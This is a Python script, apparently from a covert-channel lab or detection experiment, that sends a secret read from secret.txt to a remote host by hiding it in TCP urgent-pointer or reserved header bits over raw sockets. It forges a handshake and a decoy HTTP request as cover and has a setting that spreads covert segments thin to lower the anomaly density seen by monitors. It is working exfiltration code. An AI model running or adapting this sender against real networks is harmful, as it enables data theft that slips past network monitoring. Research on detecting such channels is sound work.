#!/usr/bin/env python3
import argparse
import os
import random
import socket
import sys
import time

import covert_channel as cc
import tcpkit

HERE = os.path.dirname(os.path.abspath(__file__))

def load_conf(path):
    conf = {}
    try:
        with open(path) as f:
            for line in f:
                line = line.split('#', 1)[0].strip()
                if '=' in line:
                    k, v = line.split('=', 1)
                    conf[k.strip()] = v.strip()
    except FileNotFoundError:
        pass
    return conf


def local_ip_toward(dst):
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        s.connect((dst, 9))
        return s.getsockname()[0]
    finally:
        s.close()


def main():
    conf = load_conf(os.path.join(HERE, 'attacker.conf'))
    ap = argparse.ArgumentParser(description='TCP header covert channel sender')
    ap.add_argument('--secret', help='secret string (default: contents of secret.txt)')
    ap.add_argument('--target', default=conf.get('target_ip', '203.0.113.20'))
    ap.add_argument('--port', type=int, default=int(conf.get('covert_port', 9000)))
    ap.add_argument('--field', type=int, default=int(conf.get('field_id', 0)), help='0=urgptr 1=urgptr8 2=reserved4')
    ap.add_argument('--redundancy', type=int, default=int(conf.get('redundancy', 5)))
    ap.add_argument('--stego-period', type=int, default=int(conf.get('stego_period', 1)), help='1=loud; N=one covert segment per N (anomaly density 1/N)')
    ap.add_argument('--seg-delay', type=float, default=float(conf.get('seg_delay', 0.02)))
    ap.add_argument('--src', default=None, help='override source IP')
    args = ap.parse_args()

    if args.secret is None:
        try:
            with open(os.path.join(HERE, 'secret.txt')) as f:
                args.secret = f.read().strip()
        except FileNotFoundError:
            args.secret = 'NO_SECRET'
    secret = args.secret.encode('utf-8', 'replace')

    field = cc.field_by_id(args.field)
    src = args.src or local_ip_toward(args.target)
    dst = args.target
    dport = args.port
    sport = random.randint(20000, 60000)
    isn = random.randint(0, 0xFFFFFFFF)
    ack = random.randint(0, 0xFFFFFFFF)
    payload = b'GET / HTTP/1.1\r\nHost: target\r\nUser-Agent: curl/7.8\r\n\r\n'

    print('[attacker] %s:%d -> %s:%d  field=%s  secret=%d bytes  redundancy=%d  stego_period=%d'
          % (src, sport, dst, dport, field.name, len(secret), args.redundancy, args.stego_period))

    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_RAW)
        s.setsockopt(socket.IPPROTO_IP, socket.IP_HDRINCL, 1)
    except PermissionError:
        print('ERROR: raw socket needs root. Re-run with sudo.', file=sys.stderr)
        sys.exit(1)

    def send(tcp_fields, data=b''):
        seg = tcpkit.build_tcp_packet(src, dst, tcp_fields, data)
        ip = tcpkit.build_ip(src, dst, len(seg), ip_id=random.randint(0, 0xFFFF))
        s.sendto(ip + seg, (dst, 0))

    send({'sport': sport, 'dport': dport, 'seq': isn, 'ack': 0, 'flag_syn': 1,
          'window': 64240})
    time.sleep(args.seg_delay)
    seq = isn + 1

    values = cc.encode(secret, field, redundancy=args.redundancy)
    covert_sent = 0
    total_sent = 0
    for v in values:
        for _ in range(args.stego_period - 1):
            send({'sport': sport, 'dport': dport, 'seq': seq, 'ack': ack,
                  'flag_psh': 1, 'flag_ack': 1, 'window': 64240}, payload)
            seq += len(payload)
            total_sent += 1
            time.sleep(args.seg_delay)
        tf = {'sport': sport, 'dport': dport, 'seq': seq, 'ack': ack,
              'flag_psh': 1, 'flag_ack': 1, 'window': 64240}
        field.embed(tf, v)
        send(tf, payload)
        seq += len(payload)
        covert_sent += 1
        total_sent += 1
        time.sleep(args.seg_delay)

    send({'sport': sport, 'dport': dport, 'seq': seq, 'ack': ack,
          'flag_fin': 1, 'flag_ack': 1, 'window': 64240})
    s.close()

    density = covert_sent / total_sent if total_sent else 0
    print('[attacker] done: %d segments (%d covert, anomaly density %.2f) to %s:%d'
          % (total_sent, covert_sent, density, dst, dport))
    print('[attacker] secret sent: "%s"' % secret.decode('utf-8', 'replace'))


if __name__ == '__main__':
    main()
